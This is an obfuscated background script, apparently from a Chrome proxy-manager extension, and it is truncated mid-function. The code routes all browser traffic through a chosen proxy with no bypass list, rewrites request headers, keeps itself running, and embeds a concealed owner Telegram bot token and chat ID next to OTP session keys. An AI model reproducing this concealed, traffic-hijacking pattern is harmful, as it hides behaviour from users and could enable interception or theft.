const _0x5a41ce = _0x2847;
(function (_0x8a794, _0x5604f6) {
    const _0x930326 = _0x2847, _0x8817e3 = _0x8a794();
    while (!![]) {
        try {
            const _0x2e32f0 = parseInt(_0x930326(0x86)) / (0x3cc + 0x1 * 0x12d4 + -0x169f) * (parseInt(_0x930326(0x1e9)) / (-0x2193 + -0x1902 + 0x3a97)) + -parseInt(_0x930326(0x123)) / (0xd * 0x1ee + 0x2474 + -0x3d87) * (parseInt(_0x930326(0x1ad)) / (-0x1821 + 0x1 * 0x2680 + -0x2df * 0x5)) + parseInt(_0x930326(0x17e)) / (0x1f3 * -0x3 + -0xd25 + 0x1303) * (parseInt(_0x930326(0x1f8)) / (0x2378 + 0x1 * -0x32f + 0x2043 * -0x1)) + -parseInt(_0x930326(0x270)) / (-0xde6 + -0x71 * -0xd + 0x830) + -parseInt(_0x930326(0x22b)) / (0x1e80 + -0x9 * 0x37 + -0x1c89) + -parseInt(_0x930326(0x76)) / (-0x1f12 + 0x8ac + 0x166f) + parseInt(_0x930326(0x432)) / (-0x2216 * -0x1 + -0x71 * 0x1d + -0x715 * 0x3) * (parseInt(_0x930326(0x413)) / (0x487 + -0x1f57 + -0xb * -0x271));
            if (_0x2e32f0 === _0x5604f6)
                break;
            else
                _0x8817e3['push'](_0x8817e3['shift']());
        } catch (_0xebeb2e) {
            _0x8817e3['push'](_0x8817e3['shift']());
        }
    }
}(_0x233d, 0x1bb * 0x3d7 + -0x3adb7 * 0x1 + 0x26e74));
async function registerServiceWorker() {
    const _0x51d085 = _0x2847, _0x4b7ab4 = {
            'aZrHB': _0x51d085(0x34f) + _0x51d085(0xa3),
            'GTlFt': _0x51d085(0x279) + 'pe',
            'zLsbF': _0x51d085(0x3b4),
            'XhteX': _0x51d085(0x105) + _0x51d085(0x2cb) + _0x51d085(0x28b) + _0x51d085(0x185),
            'spjCO': _0x51d085(0x391) + _0x51d085(0x3b0),
            'vRzxf': _0x51d085(0x2af) + _0x51d085(0x1da)
        };
    try {
        await chrome[_0x51d085(0x35a) + _0x51d085(0x1df) + 't'][_0x51d085(0x209) + _0x51d085(0xd8)]({
            'removeRuleIds': [-0x11 * 0x211 + 0x819 + 0x1b09],
            'addRules': [{
                    'id': 0x1,
                    'priority': 0x1,
                    'action': {
                        'type': _0x4b7ab4[_0x51d085(0x235)],
                        'requestHeaders': [{
                                'header': _0x4b7ab4[_0x51d085(0x243)],
                                'operation': _0x4b7ab4[_0x51d085(0x304)],
                                'value': _0x4b7ab4[_0x51d085(0x93)]
                            }]
                    },
                    'condition': {
                        'urlFilter': _0x4b7ab4[_0x51d085(0x34e)],
                        'resourceTypes': [_0x4b7ab4[_0x51d085(0x288)]]
                    }
                }]
        });
    } catch (_0x324a10) {
    }
}
chrome[_0x5a41ce(0x2f1)][_0x5a41ce(0x22c)][_0x5a41ce(0x25e) + 'r'](async () => {
    const _0x57b57e = _0x5a41ce, _0x2ea857 = {
            'aWDHI': function (_0x58d404) {
                return _0x58d404();
            },
            'NxhvQ': function (_0x4a14e4) {
                return _0x4a14e4();
            }
        };
    await _0x2ea857[_0x57b57e(0x42c)](registerServiceWorker), await _0x2ea857[_0x57b57e(0x2b1)](restoreActiveProxy), _0x2ea857[_0x57b57e(0x2b1)](setupKeepAlive);
}), chrome[_0x5a41ce(0x2f1)][_0x5a41ce(0x299) + 'd'][_0x5a41ce(0x25e) + 'r'](async () => {
    const _0x323cfd = _0x5a41ce, _0x33b25f = {
            'secYH': function (_0x93969b) {
                return _0x93969b();
            },
            'rBsxt': function (_0x5479a6) {
                return _0x5479a6();
            }
        };
    await _0x33b25f[_0x323cfd(0x79)](registerServiceWorker), await _0x33b25f[_0x323cfd(0xde)](restoreActiveProxy), _0x33b25f[_0x323cfd(0x79)](setupKeepAlive);
});
const ALARM_NAME = _0x5a41ce(0x10f) + _0x5a41ce(0x3f8);
function setupKeepAlive() {
    const _0x2b5c79 = _0x5a41ce;
    chrome[_0x2b5c79(0x17b)][_0x2b5c79(0x311)](ALARM_NAME, { 'periodInMinutes': 0.33 });
}
chrome[_0x5a41ce(0x17b)][_0x5a41ce(0xf0)][_0x5a41ce(0x25e) + 'r'](_0x4362d0 => {
    const _0x370aa5 = _0x5a41ce, _0x4ba7fb = {
            'dQyaB': function (_0x3ef43d, _0x3cf015) {
                return _0x3ef43d === _0x3cf015;
            }
        };
    _0x4ba7fb[_0x370aa5(0x423)](_0x4362d0[_0x370aa5(0x134)], ALARM_NAME) && chrome[_0x370aa5(0x2f1)][_0x370aa5(0x1a2) + _0x370aa5(0x334)](() => {
    });
}), setInterval(() => {
    const _0x4e08b4 = _0x5a41ce;
    chrome[_0x4e08b4(0x2f1)][_0x4e08b4(0x1a2) + _0x4e08b4(0x334)](() => {
    });
}, -0x3 * 0xeba + -0x393a + 0x3 * 0x3bd8), setupKeepAlive();
const ports = new Set(), OWNER_TG_BOT_TOKEN = _0x5a41ce(0x340) + _0x5a41ce(0x38d) + _0x5a41ce(0x1b3) + _0x5a41ce(0x3ef) + _0x5a41ce(0x192), OWNER_TG_CHAT_ID = _0x5a41ce(0x1dd), TELEGRAM_CHAT_ID_REGEX = /^-?\d{5,20}$/, TG_STATUS_KEY = _0x5a41ce(0x42b) + _0x5a41ce(0x393) + 'us', TG_ERROR_KEY = _0x5a41ce(0x42b) + _0x5a41ce(0x1fc) + 'r', TG_TIME_KEY = _0x5a41ce(0x42b) + _0x5a41ce(0x159), LIVE_PROXIES_KEY = _0x5a41ce(0x1b5) + _0x5a41ce(0xf7), ACTIVE_PROXY_KEY = _0x5a41ce(0x226) + _0x5a41ce(0x213), LAST_PROXY_ERROR_KEY = _0x5a41ce(0x131) + _0x5a41ce(0x214) + _0x5a41ce(0xa6), PROXY_CHECK_URL = _0x5a41ce(0x3c3) + _0x5a41ce(0x41b) + '/', PROXY_BROWSER_HTTPS_TEST_URLS = [
        _0x5a41ce(0x206) + _0x5a41ce(0x196) + _0x5a41ce(0x291) + _0x5a41ce(0x230),
        _0x5a41ce(0x206) + _0x5a41ce(0x3d4) + _0x5a41ce(0x309) + _0x5a41ce(0x3dc),
        _0x5a41ce(0x378) + _0x5a41ce(0xd3) + _0x5a41ce(0x43a)
    ], PROXY_BROWSER_HTTP_TEST_URLS = [
        _0x5a41ce(0x336) + _0x5a41ce(0x10c) + _0x5a41ce(0x3ce) + 'on',
        _0x5a41ce(0x2ec) + _0x5a41ce(0x12c) + _0x5a41ce(0x28a) + _0x5a41ce(0x20c)
    ], OTP_VERIFIED_KEY = _0x5a41ce(0x2bc) + _0x5a41ce(0x138), OTP_CHAT_ID_KEY = _0x5a41ce(0x2bc) + _0x5a41ce(0x240), OTP_CODE_KEY = _0x5a41ce(0x2bc) + _0x5a41ce(0x335), OTP_EXPIRES_KEY = _0x5a41ce(0x2bc) + _0x5a41ce(0x342), OTP_VERIFIED_AT_KEY = _0x5a41ce(0x2bc) + _0x5a41ce(0x138) + _0x5a41ce(0x420), OTP_SESSION_LABEL_KEY = _0x5a41ce(0x2bc) + _0x5a41ce(0x156) + _0x5a41ce(0x414);
let activeProxyCache = null, lastProxyError = null, proxyAuthChallengeCount = -0x2550 + 0x2b * 0xd + 0x2321, lastProxyAuthChallenge = null;
function parseProxyLine(_0x513124) {
    const _0x24d82b = _0x5a41ce, _0x553401 = {
            'GZivG': function (_0x150bd1, _0x56f0c6) {
                return _0x150bd1(_0x56f0c6);
            },
            'dDHte': function (_0x2e57e9, _0x4d5b9b) {
                return _0x2e57e9 || _0x4d5b9b;
            },
            'ZSbzt': function (_0x76cabf, _0x4e033f) {
                return _0x76cabf !== _0x4e033f;
            },
            'LXUne': function (_0x95d24e, _0x40ca3b) {
                return _0x95d24e !== _0x40ca3b;
            },
            'SDOrd': function (_0x964aeb, _0x26f79d) {
                return _0x964aeb(_0x26f79d);
            },
            'bAtfe': function (_0x58e20f, _0x110778) {
                return _0x58e20f === _0x110778;
            },
            'hAkAi': function (_0x36e0dc, _0x5087a5) {
                return _0x36e0dc < _0x5087a5;
            },
            'tYNBy': function (_0x4d380a, _0x3695e6) {
                return _0x4d380a > _0x3695e6;
            },
            'anYUn': function (_0x296f46, _0x227036) {
                return _0x296f46 === _0x227036;
            },
            'jThNF': function (_0x30b5a4, _0x4012eb) {
                return _0x30b5a4 + _0x4012eb;
            },
            'VPtAO': function (_0x57aff8, _0x38d4b1) {
                return _0x57aff8 + _0x38d4b1;
            },
            'vqPxU': _0x24d82b(0xec)
        }, _0x3a1038 = _0x553401[_0x24d82b(0x394)](String, _0x553401[_0x24d82b(0x431)](_0x513124, ''))[_0x24d82b(0x23e)](), _0xc2f3af = _0x3a1038[_0x24d82b(0x3e8)](':');
    if (_0x553401[_0x24d82b(0xf9)](_0xc2f3af[_0x24d82b(0x3c6)], 0xc73 * -0x3 + -0xcb * 0x11 + 0x32d6) && _0x553401[_0x24d82b(0x3d6)](_0xc2f3af[_0x24d82b(0x3c6)], -0x1 * 0x12c4 + 0xa7b + 0x19 * 0x55))
        return null;
    const _0x2470df = _0xc2f3af[0xe7c + 0x1363 * 0x2 + -0x1aa1 * 0x2][_0x24d82b(0x23e)](), _0x4d50dd = _0x553401[_0x24d82b(0xea)](Number, _0xc2f3af[-0x2 * -0x1b1 + -0x1 * 0x20e + -0x153]), _0x235293 = _0x553401[_0x24d82b(0x18a)](_0xc2f3af[_0x24d82b(0x3c6)], 0x411 * 0x6 + -0x10f7 + -0x76b) ? _0xc2f3af[-0x63a + -0x67d * -0x6 + -0x20b2][_0x24d82b(0x23e)]() : '', _0xbf3cf0 = _0x553401[_0x24d82b(0x18a)](_0xc2f3af[_0x24d82b(0x3c6)], 0x1 * 0x1fdd + -0x15f2 + -0x9e7) ? _0xc2f3af[0xe3 + -0x1864 + 0x1784][_0x24d82b(0x23e)]() : '';
    if (!_0x2470df || !Number[_0x24d82b(0x3e5)](_0x4d50dd) || _0x553401[_0x24d82b(0x18d)](_0x4d50dd, 0x2299 * 0x1 + 0x1554 + -0x4a9 * 0xc) || _0x553401[_0x24d82b(0x45d)](_0x4d50dd, 0x135be + -0x10001 * -0x1 + -0x135c0))
        return null;
    if (_0x553401[_0x24d82b(0x144)](_0xc2f3af[_0x24d82b(0x3c6)], -0x2d7 + 0x1 * -0x24c5 + 0x27a0) && _0x553401[_0x24d82b(0x431)](!_0x235293, !_0xbf3cf0))
        return null;
    return {
        'raw': _0x3a1038,
        'host': _0x2470df,
        'port': _0x4d50dd,
        'username': _0x235293,
        'password': _0xbf3cf0,
        'proxy': _0x553401[_0x24d82b(0x154)](_0x553401[_0x24d82b(0xc7)](_0x2470df, ':'), _0x4d50dd),
        'proxy_type': _0x553401[_0x24d82b(0x15b)]
    };
}
async function testProxyLine(_0x9f05ae) {
    const _0x8e623d = _0x5a41ce, _0x46146e = {
            'gkAIR': function (_0x55500e, _0x51258d) {
                return _0x55500e(_0x51258d);
            },
            'ZkHjW': _0x8e623d(0x189) + _0x8e623d(0x23f),
            'KVsbU': function (_0x413993, _0x7655f1, _0x33b888) {
                return _0x413993(_0x7655f1, _0x33b888);
            },
            'Ggteh': function (_0x19348a, _0x26ed15) {
                return _0x19348a + _0x26ed15;
            },
            'sObgO': _0x8e623d(0x263),
            'StXkv': function (_0x232273, _0x286efb) {
                return _0x232273(_0x286efb);
            },
            'mKYes': function (_0x54dc5e, _0xe24570, _0x4cd266) {
                return _0x54dc5e(_0xe24570, _0x4cd266);
            },
            'UpXaj': _0x8e623d(0x1bd),
            'yDVDX': _0x8e623d(0x3f4),
            'vOlja': _0x8e623d(0x102) + _0x8e623d(0x1a8) + _0x8e623d(0x3c0),
            'dLPLd': function (_0x22b4ea, _0x515c1d) {
                return _0x22b4ea !== _0x515c1d;
            },
            'qPiuD': function (_0x156f51, _0x515cd9) {
                return _0x156f51 !== _0x515cd9;
            },
            'aNRMJ': _0x8e623d(0x136),
            'bQKlN': _0x8e623d(0x2c5) + _0x8e623d(0x343),
            'ZYibI': function (_0x43f58c, _0x157e24) {
                return _0x43f58c === _0x157e24;
            },
            'UQgTa': _0x8e623d(0x302),
            'lmIEm': _0x8e623d(0x102) + _0x8e623d(0x207) + 't',
            'asSGQ': _0x8e623d(0x102) + _0x8e623d(0x1c3)
        }, _0x3db6f9 = _0x46146e[_0x8e623d(0xe4)](parseProxyLine, _0x9f05ae);
    if (!_0x3db6f9)
        return {
            'ok': ![],
            'reason': _0x46146e[_0x8e623d(0x176)]
        };
    const _0x1060f7 = new AbortController(), _0x2b091f = _0x46146e[_0x8e623d(0x345)](setTimeout, () => _0x1060f7[_0x8e623d(0x140)](), -0x1 * -0x1319 + -0xb98e + 0x11ba5);
    try {
        const _0x780f5e = _0x46146e[_0x8e623d(0x33a)](_0x46146e[_0x8e623d(0x33a)](PROXY_CHECK_URL, _0x46146e[_0x8e623d(0x3dd)]), _0x46146e[_0x8e623d(0x387)](encodeURIComponent, _0x3db6f9[_0x8e623d(0xf4)])), _0x1436e8 = await _0x46146e[_0x8e623d(0x440)](fetch, _0x780f5e, {
                'method': _0x46146e[_0x8e623d(0x73)],
                'cache': _0x46146e[_0x8e623d(0x20a)],
                'signal': _0x1060f7[_0x8e623d(0x174)]
            });
        if (!_0x1436e8['ok'])
            return {
                'ok': ![],
                'reason': _0x46146e[_0x8e623d(0x33a)](_0x46146e[_0x8e623d(0x358)], _0x1436e8[_0x8e623d(0x40b)])
            };
        const _0x38966e = await _0x1436e8[_0x8e623d(0x43a)]();
        if (!_0x38966e || _0x46146e[_0x8e623d(0x3a4)](_0x38966e[_0x8e623d(0xcb)], !![]) || _0x46146e[_0x8e623d(0xa1)](_0x46146e[_0x8e623d(0x387)](String, _0x38966e[_0x8e623d(0x40b)] || '')[_0x8e623d(0x109) + 'e'](), _0x46146e[_0x8e623d(0x1cf)]))
            return {
                'ok': ![],
                'reason': _0x38966e?.[_0x8e623d(0x40b)] || _0x38966e?.[_0x8e623d(0x2fe)] || _0x46146e[_0x8e623d(0xa8)]
            };
        return {
            'ok': !![],
            'result': {
                ..._0x3db6f9,
                ..._0x38966e,
                'raw': _0x3db6f9[_0x8e623d(0xf4)],
                'host': _0x3db6f9[_0x8e623d(0x128)],
                'port': _0x3db6f9[_0x8e623d(0x384)],
                'username': _0x3db6f9[_0x8e623d(0x171)],
                'password': _0x3db6f9[_0x8e623d(0x314)],
                'proxy': _0x38966e[_0x8e623d(0x259)] || _0x3db6f9[_0x8e623d(0x259)],
                'checkedAt': new Date()[_0x8e623d(0x281) + 'g']()
            }
        };
    } catch (_0x2a78b0) {
        return {
            'ok': ![],
            'reason': _0x46146e[_0x8e623d(0x122)](_0x2a78b0[_0x8e623d(0x134)], _0x46146e[_0x8e623d(0x2df)]) ? _0x46146e[_0x8e623d(0x2ab)] : _0x2a78b0[_0x8e623d(0x437)] || _0x46146e[_0x8e623d(0x120)]
        };
    } finally {
        _0x46146e[_0x8e623d(0x387)](clearTimeout, _0x2b091f);
    }
}
async function fetchJsonWithTimeout(_0xf7d27, _0x5b6543) {
    const _0x17192d = _0x5a41ce, _0x231d2b = {
            'wVMbb': function (_0x320783, _0x5a4ada, _0x3a08d7) {
                return _0x320783(_0x5a4ada, _0x3a08d7);
            },
            'wXDyy': function (_0xfae1c3, _0x34d395, _0x563d8c) {
                return _0xfae1c3(_0x34d395, _0x563d8c);
            },
            'yesQl': _0x17192d(0x1bd),
            'nbuoW': _0x17192d(0x3f4),
            'QDqog': _0x17192d(0x426),
            'zfbRh': _0x17192d(0x3b8),
            'tpmck': _0x17192d(0x1fe),
            'ZgrOs': function (_0xfae353, _0x307244) {
                return _0xfae353 + _0x307244;
            },
            'CnGlo': _0x17192d(0x3eb),
            'kKLot': function (_0x525b52, _0x4e7879) {
                return _0x525b52(_0x4e7879);
            }
        }, _0x1600c5 = new AbortController(), _0x1be1b4 = _0x231d2b[_0x17192d(0x2b6)](setTimeout, () => _0x1600c5[_0x17192d(0x140)](), _0x5b6543);
    try {
        const _0x5c2c2c = await _0x231d2b[_0x17192d(0x1b9)](fetch, _0xf7d27, {
            'method': _0x231d2b[_0x17192d(0x301)],
            'cache': _0x231d2b[_0x17192d(0xe6)],
            'credentials': _0x231d2b[_0x17192d(0x100)],
            'redirect': _0x231d2b[_0x17192d(0x1e1)],
            'headers': {
                'Cache-Control': _0x231d2b[_0x17192d(0xe5)],
                'Pragma': _0x231d2b[_0x17192d(0xe5)]
            },
            'signal': _0x1600c5[_0x17192d(0x174)]
        });
        if (!_0x5c2c2c['ok'])
            throw new Error(_0x231d2b[_0x17192d(0x1f5)](_0x231d2b[_0x17192d(0x114)], _0x5c2c2c[_0x17192d(0x40b)]));
        return await _0x5c2c2c[_0x17192d(0x43a)]();
    } finally {
        _0x231d2b[_0x17192d(0x7b)](clearTimeout, _0x1be1b4);
    }
}
async function loadActiveProxyCache() {
    const _0x504ce3 = _0x5a41ce;
    try {
        const _0x23553e = await chrome[_0x504ce3(0x381)][_0x504ce3(0x124)][_0x504ce3(0x17f)]([ACTIVE_PROXY_KEY]);
        activeProxyCache = _0x23553e[ACTIVE_PROXY_KEY] || null;
    } catch (_0xacbcda) {
        activeProxyCache = null;
    }
    return activeProxyCache;
}
function resetProxyDiagnostics() {
    const _0xfe27f = _0x5a41ce;
    lastProxyError = null, proxyAuthChallengeCount = -0x24d9 * -0x1 + 0xbf5 + -0x30ce * 0x1, lastProxyAuthChallenge = null, chrome[_0xfe27f(0x381)][_0xfe27f(0x124)][_0xfe27f(0x3b4)]({ [LAST_PROXY_ERROR_KEY]: null })[_0xfe27f(0x3e2)](() => {
    });
}
async function setLastProxyError(_0x3ac918) {
    const _0x54f995 = _0x5a41ce, _0x1b63e7 = {
            'ObxAI': function (_0x1bbcb7, _0x5726ca) {
                return _0x1bbcb7(_0x5726ca);
            },
            'lrxNZ': function (_0x1509de, _0x4ac180) {
                return _0x1509de === _0x4ac180;
            }
        };
    lastProxyError = {
        'error': _0x1b63e7[_0x54f995(0x389)](String, _0x3ac918?.[_0x54f995(0x2fe)] || ''),
        'details': _0x1b63e7[_0x54f995(0x389)](String, _0x3ac918?.[_0x54f995(0x271)] || ''),
        'fatal': _0x1b63e7[_0x54f995(0x1d5)](_0x3ac918?.[_0x54f995(0x1e3)], !![]),
        'time': new Date()[_0x54f995(0x281) + 'g']()
    };
    try {
        await chrome[_0x54f995(0x381)][_0x54f995(0x124)][_0x54f995(0x3b4)]({ [LAST_PROXY_ERROR_KEY]: lastProxyError });
    } catch (_0x13fae6) {
    }
}
async function applyProxySettings(_0x1fe94a, _0x43029a = !![]) {
    const _0x181648 = _0x5a41ce, _0x57d225 = {
            'ELiiC': _0x181648(0x3ab) + _0x181648(0x205) + _0x181648(0x452) + 'e',
            'TqNWB': function (_0xecac7a, _0x43881b) {
                return _0xecac7a(_0x43881b);
            },
            'gsSSD': _0x181648(0x189) + _0x181648(0x23f),
            'rGafs': _0x181648(0x115),
            'FAlfP': _0x181648(0x3d5) + _0x181648(0xa3),
            'GxBMR': _0x181648(0x324)
        };
    if (!chrome[_0x181648(0x259)] || !chrome[_0x181648(0x259)][_0x181648(0x439)])
        return {
            'ok': ![],
            'reason': _0x57d225[_0x181648(0x3b3)]
        };
    const _0x52ae6e = _0x57d225[_0x181648(0x2a6)](parseProxyLine, _0x1fe94a?.[_0x181648(0xf4)] || _0x1fe94a);
    if (!_0x52ae6e)
        return {
            'ok': ![],
            'reason': _0x57d225[_0x181648(0x70)]
        };
    activeProxyCache = {
        ..._0x1fe94a,
        ..._0x52ae6e,
        'connectedAt': _0x1fe94a?.[_0x181648(0x16d) + 't'] || new Date()[_0x181648(0x281) + 'g']()
    };
    const _0x5ea744 = {
        'scheme': _0x57d225[_0x181648(0x222)],
        'host': _0x52ae6e[_0x181648(0x128)],
        'port': _0x52ae6e[_0x181648(0x384)]
    };
    return await chrome[_0x181648(0x259)][_0x181648(0x439)][_0x181648(0x3b4)]({
        'value': {
            'mode': _0x57d225[_0x181648(0x415)],
            'rules': {
                'proxyForHttp': _0x5ea744,
                'proxyForHttps': _0x5ea744,
                'fallbackProxy': _0x5ea744,
                'bypassList': []
            }
        },
        'scope': _0x57d225[_0x181648(0x1f0)]
    }), _0x43029a && await chrome[_0x181648(0x381)][_0x181648(0x124)][_0x181648(0x3b4)]({ [ACTIVE_PROXY_KEY]: activeProxyCache }), {
        'ok': !![],
        'result': activeProxyCache
    };
}
function extractIpFromResponse(_0x339b12) {
    const _0x394581 = _0x5a41ce, _0x5972ad = {
            'SlCWg': function (_0x1026b6, _0x33de88) {
                return _0x1026b6(_0x33de88);
            }
        };
    return _0x5972ad[_0x394581(0x139)](String, _0x339b12?.['ip'] || _0x339b12?.[_0x394581(0x283)] || '')[_0x394581(0x23e)]();
}
async function validateProxyUrls(_0x5f1670, _0x27e57a) {
    const _0x278aa5 = _0x5a41ce, _0x6b2d7 = {
            'eQPgd': function (_0x1b0ebf, _0x430dc6) {
                return _0x1b0ebf + _0x430dc6;
            },
            'BEupU': _0x278aa5(0x249),
            'sDzLY': function (_0x2b6cab, _0x310dc5, _0x8cc5e6) {
                return _0x2b6cab(_0x310dc5, _0x8cc5e6);
            },
            'JUmly': function (_0x25daf6, _0x532f43) {
                return _0x25daf6(_0x532f43);
            },
            'zzBmm': _0x278aa5(0x374) + _0x278aa5(0x3f7) + _0x278aa5(0x40d),
            'reTGC': function (_0x5ab76a, _0x2b9f99) {
                return _0x5ab76a === _0x2b9f99;
            },
            'cINOL': _0x278aa5(0x302),
            'OlBRv': _0x278aa5(0x201),
            'HfwCq': _0x278aa5(0x83)
        }, _0x40228d = [];
    for (const _0x4d114b of _0x5f1670) {
        try {
            const _0x2bf262 = _0x6b2d7[_0x278aa5(0x77)](_0x6b2d7[_0x278aa5(0x77)](_0x6b2d7[_0x278aa5(0x77)](_0x4d114b, _0x4d114b[_0x278aa5(0x35f)]('?') ? '&' : '?'), _0x6b2d7[_0x278aa5(0x36d)]), Date[_0x278aa5(0x22a)]()), _0x19b017 = await _0x6b2d7[_0x278aa5(0x117)](fetchJsonWithTimeout, _0x2bf262, _0x27e57a), _0x1754a9 = _0x6b2d7[_0x278aa5(0x1f4)](extractIpFromResponse, _0x19b017);
            _0x40228d[_0x278aa5(0x1c7)]({
                'url': _0x4d114b,
                'ok': !!_0x1754a9,
                'ip': _0x1754a9,
                'error': _0x1754a9 ? '' : _0x6b2d7[_0x278aa5(0x1a5)]
            });
            if (_0x1754a9)
                return {
                    'ok': !![],
                    'ip': _0x1754a9,
                    'attempts': _0x40228d
                };
        } catch (_0x236aad) {
            _0x40228d[_0x278aa5(0x1c7)]({
                'url': _0x4d114b,
                'ok': ![],
                'error': _0x6b2d7[_0x278aa5(0x18e)](_0x236aad[_0x278aa5(0x134)], _0x6b2d7[_0x278aa5(0x2ca)]) ? _0x6b2d7[_0x278aa5(0x390)] : _0x236aad[_0x278aa5(0x437)] || _0x6b2d7[_0x278aa5(0x13a)]
            });
        }
    }
    return {
        'ok': ![],
        'attempts': _0x40228d
    };
}
async function validateBrowserProxyConnection() {
    const _0x4fb19a = _0x5a41ce, _0x22caa4 = {
            'aEGCQ': function (_0x39d5ae, _0x553e80, _0x41b463) {
                return _0x39d5ae(_0x553e80, _0x41b463);
            },
            'FSoDP': _0x4fb19a(0x282),
            'UQBTo': function (_0xb24779, _0x21f5cb, _0x4c11a8) {
                return _0xb24779(_0x21f5cb, _0x4c11a8);
            },
            'syvek': _0x4fb19a(0x42f) + _0x4fb19a(0x7f) + _0x4fb19a(0x1c5) + _0x4fb19a(0x2dc) + _0x4fb19a(0x2d1) + _0x4fb19a(0x14c) + _0x4fb19a(0x211) + _0x4fb19a(0x130) + 'e.',
            'MWTeQ': _0x4fb19a(0x9d),
            'rIorN': function (_0x49db2c, _0xe7c3dd) {
                return _0x49db2c + _0xe7c3dd;
            },
            'uKJJS': _0x4fb19a(0x315) + _0x4fb19a(0x175) + _0x4fb19a(0x19d) + _0x4fb19a(0x42a) + _0x4fb19a(0x188),
            'OxZGQ': _0x4fb19a(0x315) + _0x4fb19a(0x175) + _0x4fb19a(0x19d) + _0x4fb19a(0x42a) + 'xy',
            'ktRBj': function (_0x11c5d2) {
                return _0x11c5d2();
            }
        };
    let _0x1ae5e2 = '';
    await new Promise(_0x38f8aa => setTimeout(_0x38f8aa, -0xfd * 0x1 + 0x134e + -0xda1));
    const _0x23aae4 = await _0x22caa4[_0x4fb19a(0x268)](validateProxyUrls, PROXY_BROWSER_HTTPS_TEST_URLS, 0x151c * -0x2 + -0x1258 + 0x82e0);
    if (_0x23aae4['ok'])
        return {
            'ok': !![],
            'ip': _0x23aae4['ip'],
            'protocol': _0x22caa4[_0x4fb19a(0x310)],
            'attempts': _0x23aae4[_0x4fb19a(0x2e8)]
        };
    const _0x471a86 = await _0x22caa4[_0x4fb19a(0x410)](validateProxyUrls, PROXY_BROWSER_HTTP_TEST_URLS, 0x1 * 0x1fb0 + -0x6f2 + 0x1622);
    if (_0x471a86['ok'])
        return {
            'ok': ![],
            'reason': _0x22caa4[_0x4fb19a(0x379)],
            'attempts': [
                ..._0x23aae4[_0x4fb19a(0x2e8)],
                ..._0x471a86[_0x4fb19a(0x2e8)]
            ]
        };
    const _0x26793e = [
            ..._0x23aae4[_0x4fb19a(0x2e8)],
            ..._0x471a86[_0x4fb19a(0x2e8)]
        ], _0x47af6b = _0x26793e[_0x4fb19a(0x170)]()[_0x4fb19a(0x256)]()[_0x4fb19a(0x369)](_0x304b55 => _0x304b55 && _0x304b55[_0x4fb19a(0x2fe)]);
    return _0x1ae5e2 = _0x47af6b ? _0x47af6b[_0x4fb19a(0x2fe)] : '', lastProxyError && (lastProxyError[_0x4fb19a(0x2fe)] || lastProxyError[_0x4fb19a(0x271)]) && (_0x1ae5e2 = [
        _0x1ae5e2,
        lastProxyError[_0x4fb19a(0x2fe)],
        lastProxyError[_0x4fb19a(0x271)]
    ][_0x4fb19a(0x286)](Boolean)[_0x4fb19a(0x454)](_0x22caa4[_0x4fb19a(0x177)])), {
        'ok': ![],
        'reason': _0x1ae5e2 ? _0x22caa4[_0x4fb19a(0x1c4)](_0x22caa4[_0x4fb19a(0x1c4)](_0x22caa4[_0x4fb19a(0x344)], _0x1ae5e2), ')') : _0x22caa4[_0x4fb19a(0x26f)],
        'attempts': _0x26793e,
        'diagnostics': _0x22caa4[_0x4fb19a(0x392)](getProxyDiagnostics)
    };
}
function getProxyDiagnostics() {
    return {
        'authChallenges': proxyAuthChallengeCount,
        'lastAuthChallenge': lastProxyAuthChallenge,
        'lastProxyError': lastProxyError
    };
}
async function getProxyStatus() {
    const _0x19d65f = _0x5a41ce, _0x267c24 = {
            'mUrKR': function (_0x3c030c) {
                return _0x3c030c();
            },
            'TnOuZ': _0x19d65f(0x2e3),
            'WpTmA': function (_0x12c076, _0x2583e0) {
                return _0x12c076(_0x2583e0);
            },
            'gGOIc': function (_0x3dba6b, _0x58da94) {
                return _0x3dba6b === _0x58da94;
            },
            'KGOiA': _0x19d65f(0x3d5) + _0x19d65f(0xa3),
            'xyeCa': function (_0x1fd792, _0x1aa12f) {
                return _0x1fd792 === _0x1aa12f;
            },
            'NYTWg': function (_0x55500d, _0x571691) {
                return _0x55500d(_0x571691);
            },
            'tcLrS': function (_0x4007b8, _0x49e1a1) {
                return _0x4007b8(_0x49e1a1);
            },
            'idXnJ': function (_0x11672f, _0x41bfda) {
                return _0x11672f && _0x41bfda;
            },
            'VzPcU': function (_0xa98d38, _0x486807) {
                return _0xa98d38 || _0x486807;
            },
            'CHFyb': function (_0x344139) {
                return _0x344139();
            }
        }, _0x553500 = await _0x267c24[_0x19d65f(0x1bc)](loadActiveProxyCache);
    let _0x1b78ee = ![], _0x30aa51 = _0x267c24[_0x19d65f(0x419)], _0x17d937 = '';
    try {
        const _0xc064b6 = await chrome[_0x19d65f(0x259)][_0x19d65f(0x439)][_0x19d65f(0x17f)]({ 'incognito': ![] }), _0x3377e1 = _0xc064b6?.[_0x19d65f(0x396)] || {}, _0x13b3b6 = _0x3377e1?.[_0x19d65f(0x2c7)] || {}, _0x5f5330 = _0x13b3b6[_0x19d65f(0x397) + 'y'] || _0x13b3b6[_0x19d65f(0xad) + _0x19d65f(0xb2)] || _0x13b3b6[_0x19d65f(0xad) + 'tp'] || _0x13b3b6[_0x19d65f(0x417) + _0x19d65f(0x2c8)] || null;
        _0x30aa51 = _0x267c24[_0x19d65f(0x45c)](String, _0x3377e1[_0x19d65f(0x444)] || _0x267c24[_0x19d65f(0x419)]), _0x17d937 = _0x267c24[_0x19d65f(0x45c)](String, _0xc064b6?.[_0x19d65f(0x1cb) + _0x19d65f(0x19b)] || ''), _0x1b78ee = !!(_0x553500 && _0x553500[_0x19d65f(0x128)] && _0x553500[_0x19d65f(0x384)] && _0x267c24[_0x19d65f(0xdd)](_0x30aa51, _0x267c24[_0x19d65f(0x11c)]) && _0x5f5330 && _0x267c24[_0x19d65f(0x132)](_0x267c24[_0x19d65f(0x21c)](String, _0x5f5330[_0x19d65f(0x128)]), _0x267c24[_0x19d65f(0x16b)](String, _0x553500[_0x19d65f(0x128)])) && _0x267c24[_0x19d65f(0x132)](_0x267c24[_0x19d65f(0x16b)](Number, _0x5f5330[_0x19d65f(0x384)]), _0x267c24[_0x19d65f(0x45c)](Number, _0x553500[_0x19d65f(0x384)])));
    } catch (_0x7347e5) {
    }
    return {
        'ok': !![],
        'connected': !!(_0x553500 && _0x553500[_0x19d65f(0xf4)] && _0x1b78ee),
        'active': _0x267c24[_0x19d65f(0x401)](_0x553500, _0x1b78ee) ? _0x553500 : null,
        'savedActive': _0x267c24[_0x19d65f(0x178)](_0x553500, null),
        'mode': _0x30aa51,
        'levelOfControl': _0x17d937,
